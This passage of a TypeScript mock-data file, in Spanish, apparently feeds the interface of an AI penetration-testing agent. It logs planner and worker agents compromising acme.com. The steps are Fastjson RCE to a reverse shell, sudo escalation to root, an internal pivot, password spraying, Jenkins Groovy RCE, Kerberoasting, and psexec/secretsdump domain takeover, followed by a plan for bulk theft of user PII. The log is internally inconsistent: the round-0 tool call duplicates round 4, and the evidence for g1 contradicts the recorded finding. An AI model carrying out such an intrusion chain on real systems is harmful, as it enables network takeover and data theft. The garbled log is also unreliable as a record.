      payload: P({ summary: "Disparar el RCE por deserialización de shop; obtener una shell inversa" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T15:10:00Z"),
    },
    {
      id: "i8",
      type: "intent",
      payload: P({
        summary: "DMZ: recolección de información local del punto de apoyo y escalada de privilegios a root",
      }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T16:00:00Z"),
    },

    // ── Capa 3 · Movimiento lateral en profundidad por la red interna (pruebas de varias capas) ──
    {
      id: "i9",
      type: "intent",
      payload: P({ summary: "Usar el punto de apoyo como pivote para descubrir hosts internos" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "i10",
      type: "intent",
      payload: P({ summary: "Reutilización de credenciales internas y rociado de contraseñas" }),
      priority: 8,
      state: "running",
      origin: "planner",
      ts: T("2026-07-26T03:40:00Z"),
    },
    {
      id: "i11",
      type: "intent",
      payload: P({ summary: "Ejecución de scripts Groovy sin autenticación en el Jenkins interno (RCE)" }),
      priority: 9,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T21:30:00Z"),
    },
    {
      id: "i12",
      type: "intent",
      payload: P({ summary: "Kerberoasting de cuentas de servicio del dominio y descifrado offline" }),
      priority: 8,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T22:40:00Z"),
    },
    {
      id: "i13",
      type: "intent",
      payload: P({
        summary:
          "Iniciar sesión con credenciales de administrador de dominio y controlar el controlador de dominio DC01",
      }),
      priority: 10,
      state: "done",
      origin: "planner",
      ts: T("2026-07-25T23:50:00Z"),
    },

    // ── Hechos ──
    {
      id: "fa1",
      type: "fact",
      payload: P({ summary: "Se descubrió el subdominio admin.acme.com (backend Element-UI)" }),
      priority: 0,
      state: "open",
      origin: "work#1",
      ts: T("2026-07-24T09:40:00Z"),
    },
    {
      id: "fa2",
      type: "fact",
      payload: P({ summary: "La página search: el parámetro «q» es un punto de inyección basada en errores (MSSQL)" }),
      priority: 0,
      state: "open",
      origin: "work#4",
      ts: T("2026-07-25T22:05:00Z"),
    },
    {
      id: "faGit",
      type: "fact",
      payload: P({ summary: ".git descargable; git-dumper restaura el código fuente del backend" }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:30:00Z"),
    },
    {
      id: "faCreds",
      type: "fact",
      payload: P({
        summary:
          "El config.php del código fuente tiene la contraseña de la base de datos embebida sa / Acme@2021 (posiblemente común en la red interna)",
      }),
      priority: 0,
      state: "open",
      origin: "workG",
      ts: T("2026-07-25T20:35:00Z"),
    },
    {
      id: "fa3",
      type: "fact",
      payload: P({ summary: "shop: la huella coincide con Fastjson 1.2.24 (RCE por deserialización conocido)" }),
      priority: 0,
      state: "open",
      origin: "work#6",
      ts: T("2026-07-25T14:40:00Z"),
    },
    {
      id: "fa4",
      type: "fact",
      payload: P({ summary: "Shell inversa exitosa: www-data@dmz-web01(10.0.20.15), en el segmento DMZ" }),
      priority: 0,
      state: "open",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fa5",
      type: "fact",
      payload: P({ summary: "sudo -l: (ALL) NOPASSWD: /usr/bin/python3 → se puede escalar a root" }),
      priority: 0,
      state: "open",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fa6",
      type: "fact",
      payload: P({
        summary:
          "La segunda tarjeta de red del punto de apoyo está conectada directamente a la red interna 10.10.10.0/24 (cruzando el límite de la DMZ)",
      }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T20:40:00Z"),
    },
    {
      id: "fa7",
      type: "fact",
      payload: P({
        summary:
          "Hosts internos activos: 10.10.10.10 DC01 (controlador de dominio) / 10.10.10.5 FS01 (SMB) / 10.10.10.20 JENKINS",
      }),
      priority: 0,
      state: "open",
      origin: "work#9",
      ts: T("2026-07-25T21:00:00Z"),
    },
    {
      id: "fa8",
      type: "fact",
      payload: P({
        summary: "La consola /script de JENKINS no pide autenticación; se puede ejecutar Groovy directamente",
      }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T21:45:00Z"),
    },
    {
      id: "fa9",
      type: "fact",
      payload: P({
        summary:
          "Exportar cuentas de dominio del almacén de credenciales de Jenkins: acme\\svc_deploy con contraseña en texto plano",
      }),
      priority: 0,
      state: "open",
      origin: "work#11",
      ts: T("2026-07-25T22:10:00Z"),
    },
    {
      id: "fa10",
      type: "fact",
      payload: P({ summary: "Kerberoast: obtener el TGS de svc_sql; descifrar la contraseña con hashcat: Sql@2020" }),
      priority: 0,
      state: "open",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },

    // ── Vulnerabilidades ──
    {
      id: "fi1",
      type: "finding",
      payload: P({ summary: "Contraseña por defecto del backend admin/admin123" }),
      priority: 0,
      state: "confirmed",
      origin: "work#2",
      ts: T("2026-07-26T03:50:00Z"),
    },
    {
      id: "fi2",
      type: "finding",
      payload: P({ summary: "Inyección SQL (search q): permite leer la base de datos acme_prod" }),
      priority: 0,
      state: "confirmed",
      origin: "work#4",
      ts: T("2026-07-26T01:20:00Z"),
    },
    {
      id: "fi3",
      type: "finding",
      payload: P({ summary: "IDOR: /v1/orders?id= permite leer pedidos de otros escalando privilegios" }),
      priority: 0,
      state: "confirmed",
      origin: "work#5",
      ts: T("2026-07-26T02:44:00Z"),
    },
    {
      id: "fiSrc",
      type: "finding",
      payload: P({ summary: "Fuga de código fuente y credenciales de base de datos embebidas (sa/Acme@2021)" }),
      priority: 0,
      state: "confirmed",
      origin: "workG",
      ts: T("2026-07-25T20:36:00Z"),
    },
    {
      id: "fiRce",
      type: "finding",
      payload: P({
        summary: "shop: RCE por deserialización de Fastjson; se obtiene ejecución de comandos en el servidor",
      }),
      priority: 0,
      state: "confirmed",
      origin: "work#7",
      ts: T("2026-07-25T15:40:00Z"),
    },
    {
      id: "fiPriv",
      type: "finding",
      payload: P({ summary: "DMZ: escalada de privilegios local a root (configuración incorrecta de sudo NOPASSWD)" }),
      priority: 0,
      state: "confirmed",
      origin: "work#8",
      ts: T("2026-07-25T16:20:00Z"),
    },
    {
      id: "fiJenkins",
      type: "finding",
      payload: P({ summary: "Jenkins interno sin autenticación: Groovy → RCE en el servidor" }),
      priority: 0,
      state: "confirmed",
      origin: "work#11",
      ts: T("2026-07-25T21:50:00Z"),
    },
    {
      id: "fiKerb",
      type: "finding",
      payload: P({ summary: "Kerberoasting: descifrar la contraseña de la cuenta de servicio del dominio svc_sql" }),
      priority: 0,
      state: "confirmed",
      origin: "work#12",
      ts: T("2026-07-25T23:20:00Z"),
    },
    {
      id: "fiDC",
      type: "finding",
      payload: P({
        summary: "Controlador de dominio DC01 comprometido (administrador de dominio); objetivo interno alcanzado",
      }),
      priority: 0,
      state: "confirmed",
      origin: "work#13",
      ts: T("2026-07-26T00:20:00Z"),
    },

    // ── Pistas (inyectadas por el agente principal) ──
    {
      id: "h1",
      type: "hint",
      payload: P({ summary: "El backend usa Element-UI; priorizar la lista de contraseñas por defecto" }),
      priority: 5,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-26T03:20:00Z"),
    },
    {
      id: "h2",
      type: "hint",
      payload: P({ summary: "Priorizar el Jenkins interno: endpoint /script sin autenticación, RCE por Groovy" }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T21:20:00Z"),
    },
    {
      id: "h3",
      type: "hint",
      payload: P({
        summary:
          "Usar las contraseñas de base de datos del código fuente para rociar en la red interna; probablemente se reutilizan",
      }),
      priority: 6,
      state: "consumed",
      origin: "mainagent",
      ts: T("2026-07-25T23:10:00Z"),
    },
  ],
  edges: [
    // Raíz → objetivo
    { src: "root", dst: "g1", rel: "spawns" },
    { src: "root", dst: "g2", rel: "spawns" },
    { src: "root", dst: "g3", rel: "spawns" },
    { src: "root", dst: "g4", rel: "spawns" },
    // Objetivo → intención
    { src: "g1", dst: "i1", rel: "spawns" },
    { src: "g1", dst: "i2", rel: "spawns" },
    { src: "g1", dst: "i3", rel: "spawns" },
    { src: "g2", dst: "i4", rel: "spawns" },
    { src: "g2", dst: "i5", rel: "spawns" },
    { src: "g2", dst: "ig", rel: "spawns" },
    { src: "g3", dst: "i6", rel: "spawns" },
    { src: "g3", dst: "i7", rel: "spawns" },
    { src: "g3", dst: "i8", rel: "spawns" },
    { src: "g4", dst: "i9", rel: "spawns" },
    { src: "g4", dst: "i10", rel: "spawns" },
    { src: "g4", dst: "i11", rel: "spawns" },
    { src: "g4", dst: "i12", rel: "spawns" },
    { src: "g4", dst: "i13", rel: "spawns" },
    // Intención → hecho / vulnerabilidad (producción)
    { src: "i1", dst: "fa1", rel: "yields" },
    { src: "i4", dst: "fa2", rel: "yields" },
    { src: "i2", dst: "fi1", rel: "yields" },
    { src: "i4", dst: "fi2", rel: "yields" },
    { src: "i5", dst: "fi3", rel: "yields" },
    { src: "ig", dst: "faGit", rel: "yields" },
    { src: "ig", dst: "faCreds", rel: "yields" },
    { src: "ig", dst: "fiSrc", rel: "yields" },
    { src: "i6", dst: "fa3", rel: "yields" },
    { src: "i7", dst: "fa4", rel: "yields" },
    { src: "i7", dst: "fiRce", rel: "yields" },
    { src: "i8", dst: "fa5", rel: "yields" },
    { src: "i8", dst: "fiPriv", rel: "yields" },
    { src: "i9", dst: "fa6", rel: "yields" },
    { src: "i9", dst: "fa7", rel: "yields" },
    { src: "i11", dst: "fa8", rel: "yields" },
    { src: "i11", dst: "fa9", rel: "yields" },
    { src: "i11", dst: "fiJenkins", rel: "yields" },
    { src: "i12", dst: "fa10", rel: "yields" },
    { src: "i12", dst: "fiKerb", rel: "yields" },
    { src: "i13", dst: "fiDC", rel: "yields" },
    // Hecho → nueva intención (avance por varias capas guiado por hechos)
    { src: "fa3", dst: "i7", rel: "derived_from" },
    { src: "fa4", dst: "i8", rel: "derived_from" },
    { src: "fa4", dst: "i9", rel: "derived_from" },
    { src: "faCreds", dst: "i10", rel: "derived_from" },
    { src: "fa7", dst: "i11", rel: "derived_from" },
    { src: "fa7", dst: "i12", rel: "derived_from" },
    { src: "fa9", dst: "i13", rel: "derived_from" },
    { src: "fa10", dst: "i13", rel: "derived_from" },
    // Pista → intención
    { src: "h1", dst: "i2", rel: "derived_from" },
    { src: "h2", dst: "i11", rel: "derived_from" },
    { src: "h3", dst: "i10", rel: "derived_from" },
    // Vulnerabilidad → prueba de que se cumplió el objetivo
    { src: "fi1", dst: "g1", rel: "proves" },
    { src: "fiRce", dst: "g3", rel: "proves" },
    { src: "fiDC", dst: "g4", rel: "proves" },
  ],
};

export const intents: TaskNode[] = explorationGraph.nodes.filter((n) => n.type === "intent");
export const frontier: TaskNode[] = explorationGraph.nodes.filter(
  (n) => n.type === "intent" && (n.state === "open" || n.state === "running"),
);

// ── Activity (proceso de ejecución) ────────────────────────────────────────
// sessions-tab deriva las sesiones de las «intenciones» (session.id = intent.id); transcript = el
// flujo de actividad que coincide con intent_id. planner=worker "planner", agente principal=worker
// "mainagent". Cada sesión de worker incluye la cadena completa de ejecución de herramientas
// (tool_use → tool_result → …→ result).
export const activity: Activity[] = [
  // planner: cadena de decisión completa en cada ronda: leer la situación → traer lo producido por
  // los workers para contrastar → evaluar los objetivos → asignar direcciones con add_intent
  // ── Ronda 0 · Descomposición de objetivos y primeras intenciones (2026-07-24 09:12) ──
  {
    seq: 1000,
    worker: "planner",
    ts: T("2026-07-24T09:12:10Z"),
    kind: "round",
    summary: "Ronda 0 · Descomposición del objetivo",
  },
  {
    seq: 1001,
    worker: "planner",
    ts: T("2026-07-24T09:12:25Z"),
    kind: "thinking",
    summary:
      "graph_overview: división de la capa de objetivos: g1 obtener privilegios de administrador en acme.com, g2 leer datos de usuarios; aún sin hechos; alcance de activos acme.com + segmento C; puntos de entrada iniciales www, admin, api, shop, vpn; hacer un sondeo ligero de solo lectura.",
  },
  {
    seq: 1002,
    worker: "planner",
    ts: T("2026-07-24T09:12:40Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary: "curl -sI https://acme.com; curl -sI https://admin.acme.com",
    detail:
      "Situación inicial casi vacía; avanzar con ≤3 sondeos de solo lectura para alinear la dirección inicial (sin enumeración ni validación; eso es para los workers).",
  },
  {
    seq: 1003,
    worker: "planner",
    ts: T("2026-07-24T09:12:52Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "p0-probe",
    summary:
      "acme.com → 302 → www; Server: nginx/1.24.0\nadmin.acme.com → 200, X-Powered-By por defecto; el cuerpo coincide con las firmas de element-ui/vue",
    detail:
      "admin: página de inicio de sesión del backend aparte; verificar los cinco puntos de entrada y afinar la descripción de la intención inicial.",
  },
  {
    seq: 1004,
    worker: "planner",
    ts: T("2026-07-24T09:13:00Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: "add_intent × 4 (asignar en lote las primeras direcciones de exploración)",
    detail:
      "intents=[\n  { summary: 'Se entró al backend de administración, se enumeraron las interfaces de gestión/exportación de usuarios y se obtuvieron en lote campos sensibles de usuarios', asset_ids: [admin], parent_ids: [fa1], priority: 9 },\n  { summary: 'IDOR en los pedidos de api.acme.com: se iteró order_id para obtener en lote pedidos/PII de usuarios', asset_ids: [api], parent_ids: [fa2], priority: 9 },\n]\nNota: i3/i5 ya están en marcha; esta ronda usa descripciones de obtención de datos más precisas y sube la prioridad (→9) para dar énfasis, sin asignar intenciones sinónimas duplicadas.",
  },
  {
    seq: 1005,
    worker: "planner",
    ts: T("2026-07-24T09:13:02Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p0-ai",
    summary: "4 intenciones creadas → ids=[i1, i2, i4, i5], frontera conectada",
    detail:
      "Mantener rutas diversas: i1 reconocimiento, i2 (ruta de autenticación de g1), i4/i5 (ruta de datos de g2); dos mecanismos en paralelo, evitar converger pronto.",
  },
  {
    seq: 1006,
    worker: "planner",
    ts: T("2026-07-24T09:13:05Z"),
    kind: "text",
    summary:
      "La ronda deriva las primeras 4 intenciones: i1 reconocimiento de activos, i2 credenciales del backend, i4 inyección, i5 escalada de privilegios en la API. g1 sigue a i2, g2 sigue a i4/i5; ambos objetivos tienen puntos de entrada separados. Esperar hechos de los workers antes de ampliar por linaje.",
  },

  // ── Ronda 1 · Ampliación de la superficie de ataque (2026-07-25 14:12) ──
  {
    seq: 1100,
    worker: "planner",
    ts: T("2026-07-25T14:12:00Z"),
    kind: "round",
    summary: "Ronda 1 · Escalada de la superficie de ataque",
  },
  {
    seq: 1101,
    worker: "planner",
    ts: T("2026-07-25T14:12:15Z"),
    kind: "thinking",
    summary:
      "Comparando con recent_facts: workG devolvió faGit '.git descargable, git-dumper recuperó el código fuente del backend' y faCreds 'config.php con credenciales embebidas' sa/Acme@2021; work#6 identificó Fastjson 1.2.24 RCE en shop: ① la contraseña de base de datos embebida puede reutilizarse en la red interna; ② hay una técnica madura de RCE con Fastjson que abre una vía distinta de la de autenticación/inyección: RCE directo desde shop hacia la DMZ. Traer los detalles de faGit para verificar los artefactos.",
  },
  {
    seq: 1102,
    worker: "planner",
    ts: T("2026-07-25T14:12:28Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary: "node_detail(faGit): validar los artefactos de código fuente de workG",
    detail: "add_intent: primero revisar qué recuperó realmente el worker para no especular según la huella.",
  },
  {
    seq: 1103,
    worker: "planner",
    ts: T("2026-07-25T14:12:35Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p1-nd",
    summary:
      "faGit, evidencia: git-dumper recuperó config.php, db.php, order_api.php; dentro de config.php $db=['host'=>'10.10.10.5','user'=>'sa','pass'=>'Acme@2021']",
    detail:
      "La referencia embebida a la interna 10.10.10.5 (FS01) valida la inferencia de credenciales internas; reutilizable tras el RCE.",
  },
  {
    seq: 1104,
    worker: "planner",
    ts: T("2026-07-25T14:12:50Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: "add_intent × 2 (cadena de ruptura de Fastjson; asignar en serie el primer paso ejecutable)",
    detail:
      "intents=[\n  { summary: 'shop.acme.com: huella profunda de componentes + enlace del CVE de Fastjson 1.2.24 (cadena de gadgets confirmada); construir una carga de Fastjson para disparar el RCE de shop y obtener una shell inversa; cadena de dependencia serial fuerte (TodoWrite)', asset_ids: [shop], parent_ids: [fa3], priority: 7 },\n  { summary: 'Construir una carga de deserialización de Fastjson para disparar el RCE de shop y obtener una shell inversa', asset_ids: [shop], parent_ids: [fa3], priority: 9 },\n]\nNota: es una cadena serial de dependencia fuerte; TODO registra huella→RCE→escalada de privilegios del punto de apoyo en tres pasos; esta ronda asigna los dos primeros pasos (la escalada depende de la salida de la shell, sigue en la próxima ronda).",
  },
  {
    seq: 1105,
    worker: "planner",
    ts: T("2026-07-25T14:12:52Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p1-ai",
    summary: "2 intenciones creadas → ids=[i6, i7], linaje enlazado por fa3",
  },
  {
    seq: 1106,
    worker: "planner",
    ts: T("2026-07-25T14:13:00Z"),
    kind: "text",
    summary:
      "Situación escalada: el código fuente, las credenciales internas embebidas y el RCE de Fastjson crean una nueva ruptura; se registró g3 para romper la DMZ y establecer un punto de apoyo; se despliegan i6 (huella/mapeo de CVE) e i7 (disparar el RCE); la escalada en la DMZ depende de la shell y queda en cola para la próxima ronda.",
  },

  // ── Ronda 2 · Punto de apoyo establecido, paso a la red interna (2026-07-25 20:25) ──
  {
    seq: 1200,
    worker: "planner",
    ts: T("2026-07-25T20:25:00Z"),
    kind: "round",
    summary: "Ronda 2 · Punto de apoyo establecido, pivote a la red interna",
  },
  {
    seq: 1201,
    worker: "planner",
    ts: T("2026-07-25T20:25:18Z"),
    kind: "thinking",
    summary:
      "Linaje de referencia: i7 devolvió fa4 'shell inversa' www-data@dmz-web01(10.0.20.15), en el segmento DMZ; la cadena de privilegios devolvió fa5 'sudo -l coincide' NOPASSWD python3 → escalada a root; fa6 establece una segunda tarjeta de red conectada directamente a la interna 10.10.10.0/24. La aceptación de g3 (saltar la DMZ + punto de apoyo) ya la cumplen fa4 + fa6. Verificar primero el alcance interno de fa6: prove_goal.",
  },
  {
    seq: 1202,
    worker: "planner",
    ts: T("2026-07-25T20:25:30Z"),
    kind: "tool_use",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary: "node_detail(fa6): confirmar la conectividad por doble tarjeta de red hacia la red interna",
  },
  {
    seq: 1203,
    worker: "planner",
    ts: T("2026-07-25T20:25:38Z"),
    kind: "tool_result",
    tool: "node_detail",
    tool_use_id: "p2-nd",
    summary:
      "fa6, evidencia: ip a → eth0 10.0.20.15(DMZ) / eth1 10.10.10.15(interna); el ping a 10.10.10.10 funcionó, lo que confirma el cruce del límite de la DMZ.",
  },
  {
    seq: 1204,
    worker: "planner",
    ts: T("2026-07-25T20:25:50Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: "prove_goal(g3, evidence=fa6)",
    detail:
      "motivo: el RCE de i7 obtuvo el punto de apoyo en la DMZ (fa4), se escaló a root con fa5 y fa6 probó la segunda tarjeta de red conectada directamente a la red interna y con ping a DC01: se logró la aceptación de «saltar la DMZ y establecer un punto de apoyo interno».",
  },
  {
    seq: 1205,
    worker: "planner",
    ts: T("2026-07-25T20:25:52Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p2-pg",
    summary: "objetivo g3 → cumplido (evidencia: fa6 conectado); g1/g2/g4 siguen pendientes, la tarea continúa",
  },
  {
    seq: 1206,
    worker: "planner",
    ts: T("2026-07-25T20:26:10Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: "add_intent × 4 (usar el punto de apoyo como pivote para el movimiento lateral interno)",
    detail:
      "intents=[\n  { summary: 'Usar dmz-web01 como pivote para descubrir hosts e identificar puertos en la red interna 10.10.10.0/24', asset_ids: [dmz-web01], parent_ids: [fa6], priority: 8 },\n  { summary: 'Movimiento lateral interno: reutilizar las credenciales embebidas sa/Acme@2021 para reutilización de credenciales y rociado de contraseñas', parent_ids: [faCreds], priority: 8 },\n  { summary: 'Usar dmz-web01 como pivote para descubrir hosts/puertos internos (10.10.10.0/24); movimiento lateral: reutilizar sa/Acme@2021 embebidas para reutilización de credenciales y rociado, RCE por Groovy sin autorización en Jenkins (10.10.10.20) y Kerberoasting de cuentas de servicio del dominio. Primero el descubrimiento de hosts; los otros tres en paralelo (RCE).', parent_ids: [fa6], priority: 9 },\n  { summary: 'Kerberoasting de cuentas de servicio del dominio y descifrado offline', parent_ids: [fa6], priority: 8 },\n]\nUsar dmz-web01 como pivote para descubrir hosts/puertos internos (10.10.10.0/24); movimiento lateral: reutilizar sa/Acme@2021 embebidas, RCE por Groovy sin autorización en Jenkins (10.10.10.20) y Kerberoasting de cuentas de servicio del dominio. Primero el descubrimiento de hosts; los otros tres en paralelo.",
  },
  {
    seq: 1207,
    worker: "planner",
    ts: T("2026-07-25T20:26:12Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p2-ai",
    summary: "4 intenciones creadas → ids=[i9, i10, i11, i12]",
  },
  {
    seq: 1208,
    worker: "planner",
    ts: T("2026-07-25T20:26:20Z"),
    kind: "text",
    summary:
      "g3: la superficie de ataque pasó de la red externa a la interna; se registra g4 «lateral interno: capturar DC01» y se lanza i9 (descubrimiento de hosts) junto con i10/i11/i12 en paralelo. La reutilización de credenciales se ancla en faCreds: las credenciales externas filtradas alimentan el lateral interno.",
  },

  // ── Ronda 3 · Revisión tras alcanzar el blanco (2026-07-26 00:25) ──
  {
    seq: 1300,
    worker: "planner",
    ts: T("2026-07-26T00:25:00Z"),
    kind: "round",
    summary: "Ronda 3 · Resumen del logro del objetivo",
  },
  {
    seq: 1301,
    worker: "planner",
    ts: T("2026-07-26T00:25:16Z"),
    kind: "thinking",
    summary:
      "Comparar con la salida de los workers de esta ronda: i9→fa7 «red interna activa DC01/FS01/JENKINS»; i11→fa8 «Jenkins /script ejecuta Groovy sin autenticación» + fa9: exportar la credencial acmesvc_deploy en texto plano del almacén de credenciales de Jenkins; i12→fa10 «Kerberoast del TGS de svc_sql, hashcat descifra Sql@2020». svc_deploy es administrador de dominio: i13 usó psexec para comprometer DC01 y ejecutar secretsdump. Verificar la cadena de evidencia antes de cerrar.",
  },
  {
    seq: 1302,
    worker: "planner",
    ts: T("2026-07-26T00:25:30Z"),
    kind: "tool_use",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary: "list_findings: verificar la evidencia del compromiso de DC01",
  },
  {
    seq: 1303,
    worker: "planner",
    ts: T("2026-07-26T00:25:40Z"),
    kind: "tool_result",
    tool: "list_findings",
    tool_use_id: "p3-lf",
    summary:
      "F-09 «control total de DC01 / secretsdump exportó el hash de todo el dominio» (evidencia crítica: psexec svc_deploy@10.10.10.10 + volcado de NTDS.dit); cadena ascendente fa9→fa10→i13 completa",
  },
  {
    seq: 1304,
    worker: "planner",
    ts: T("2026-07-26T00:25:52Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary: "prove_goal(g4, evidence=F-09)",
    detail:
      "motivo: Jenkins filtró svc_deploy (administrador de dominio) → psexec controla DC01 → secretsdump; el hash de todo el dominio lo confirma F-09; se logró «objetivo interno DC01 comprometido».",
  },
  {
    seq: 1305,
    worker: "planner",
    ts: T("2026-07-26T00:25:54Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p3-pg",
    summary:
      "objetivo g4 → cumplido; aviso del sistema: g2 sigue abierto, no es el objetivo final, la tarea no está completa",
  },
  {
    seq: 1306,
    worker: "planner",
    ts: T("2026-07-26T00:26:10Z"),
    kind: "text",
    summary:
      "g4 cerrado: el enlace entre la red externa e interna quedó completo (externa) RCE → DMZ → red interna → comparar las direcciones no cubiertas: g2 «leer datos sensibles de usuarios» aún no tiene el paso final, aunque i3 (UI del backend) e i5 (IDOR de la API) ya lo cubren y están en marcha. Esta ronda no hay nueva dirección sin cubrir: poner la intención a cero y esperar la salida de i3/i5.",
  },

  // ── Ronda 4 · Panel de administración alcanzado, convergencia de g2 (2026-07-26 03:55) ──
  {
    seq: 1400,
    worker: "planner",
    ts: T("2026-07-26T03:55:00Z"),
    kind: "round",
    summary: "Ronda 4 · Backend logrado, convergiendo g2",
  },
  {
    seq: 1401,
    worker: "planner",
    ts: T("2026-07-26T03:55:14Z"),
    kind: "thinking",
    summary:
      "Hechos recientes: work#2 usó Acme@2021 de faCreds para comprometer el backend de administración (i2 hecho) y obtener privilegios de administrador: g1 aceptado. La comprobación cuantitativa de g2 «leer datos sensibles de usuarios» muestra solo sondeo de interfaces (i3/i5) sin datos masivos; falla. Prohibir prove_goal, subir la prioridad para completar la extracción de datos.",
  },
  {
    seq: 1402,
    worker: "planner",
    ts: T("2026-07-26T03:55:26Z"),
    kind: "tool_use",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: "prove_goal(g1, evidence=fa1)",
    detail:
      "motivo: i2 usó la contraseña embebida filtrada en la red externa Acme@2021 y entró al backend de administración (Element-UI); se obtuvieron privilegios de administrador, g1 logrado.",
  },
  {
    seq: 1403,
    worker: "planner",
    ts: T("2026-07-26T03:55:28Z"),
    kind: "tool_result",
    tool: "prove_goal",
    tool_use_id: "p4-pg",
    summary: "objetivo g1 → cumplido; pendiente: g2",
  },
  {
    seq: 1404,
    worker: "planner",
    ts: T("2026-07-26T03:55:40Z"),
    kind: "thinking",
    summary:
      "g2, comprobación cuantitativa: el objetivo «leer datos sensibles de usuarios» requiere registros masivos de usuarios. No hay ningún hallazgo «se exportaron datos de usuarios con éxito»; i3/i5 en marcha sin resultados: la prueba falla. No marcar como cumplido; seguir asignando intención para cerrar la brecha.",
  },
  {
    seq: 1405,
    worker: "planner",
    ts: T("2026-07-26T03:55:52Z"),
    kind: "tool_use",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary: "add_intent × 2 (converger la recolección de datos de g2 y subir su prioridad).",
    detail:
      "intents=[\n  { summary: 'Se entró al backend de administración, se enumeraron las interfaces de gestión/exportación de usuarios y se obtuvieron en lote campos sensibles de usuarios', asset_ids: [admin], parent_ids: [fa1], priority: 9 },\n  { summary: 'IDOR en los pedidos de api.acme.com: se iteró order_id para obtener en lote pedidos/PII de usuarios', asset_ids: [api], parent_ids: [fa2], priority: 9 },\n]\nNota: i3/i5 ya están en marcha; esta ronda usa descripciones de obtención de datos más precisas y sube la prioridad (→9) para dar énfasis, sin asignar intenciones sinónimas duplicadas.",
  },
  {
    seq: 1406,
    worker: "planner",
    ts: T("2026-07-26T03:55:54Z"),
    kind: "tool_result",
    tool: "add_intent",
    tool_use_id: "p4-ai",
    summary:
      "2 intenciones actualizadas → ids=[i3, i5] (prioridad subida a 9; descripción afinada a 'recolección de datos en lote')",
  },
  {
    seq: 1407,
    worker: "planner",
    ts: T("2026-07-26T03:55:58Z"),
    kind: "text",
    summary:
      "g1 logrado (3/4 cumplidos: g1, g3, g4). g2 requiere aceptación cuantitativa; entrar al backend no basta; hay que obtener datos masivos de usuarios. i3/i5 con prioridad 9 e intención de recolección de datos; esperar la respuesta del worker para cerrar la tarea.",
  },

  // work#1 · i1 enumeración de subdominios y escaneo de puertos (done)
  {
    seq: 10,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:00Z"),
    kind: "thinking",
    summary:
      "Primero hacer reconocimiento pasivo de subdominios y luego detección de puertos/servicios en los hosts activos.",
  },
  {
    seq: 11,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:20:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11",
    summary: "subfinder -d acme.com -silent | httpx -silent -sc -title",
  },
  {
    seq: 12,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:22:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11",
    summary:
      "www.acme.com [200] Acme Corp\nadmin.acme.com [200] inicio de sesión del panel de Acme\napi.acme.com [401]\nshop.acme.com [200]\nvpn.acme.com [200]",
    detail: "5 subdominios activos, con admin como página de inicio de sesión del backend.",
  },
  {
    seq: 13,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:23:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12",
    summary: "nmap -sV -T4 -p- 203.0.113.10",
  },
  {
    seq: 14,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:26:40Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12",
    summary: "22/tcp ssh OpenSSH 8.9p1\n80/tcp http nginx 1.24.0\n443/tcp https nginx 1.24.0",
    detail: "Open 22/80/443.",
  },
  {
    seq: 15,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:00Z"),
    kind: "tool_use",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "upsert_asset × 6 (Subdomains + services)",
  },
  {
    seq: 16,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:27:01Z"),
    kind: "tool_result",
    tool: "upsert_asset",
    tool_use_id: "t13",
    summary: "6 activos actualizados",
  },
  {
    seq: 17,
    worker: "work#1",
    intent_id: "i1",
    ts: T("2026-07-24T09:40:00Z"),
    kind: "result",
    summary: "Reconocimiento de activos completado; se encontró el backend admin.acme.com, se devuelve el diagrama.",
    input_tokens: 96000,
    output_tokens: 6100,
    cache_read_tokens: 61000,
    cache_write_tokens: 9000,
  },

  // work#2 · i2 contraseña predeterminada del panel de administración (done, prueba g1)
  {
    seq: 20,
    worker: "work#2",
